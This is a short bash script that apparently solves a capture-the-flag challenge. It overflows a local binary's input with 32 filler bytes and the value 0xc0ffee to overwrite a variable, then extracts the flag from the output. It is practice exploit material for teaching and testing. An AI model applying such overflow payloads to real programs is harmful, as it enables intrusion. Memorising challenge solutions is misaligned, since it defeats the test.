#!/usr/bin/env bash
# 02 Variable overwrite from a Kali terminal: 32 bytes of name, then 0xc0ffee little-endian (printf escapes).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/02
printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xee\xff\xc0\x00\n' | ./chall | tee /tmp/o02
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o02 | head -1)"
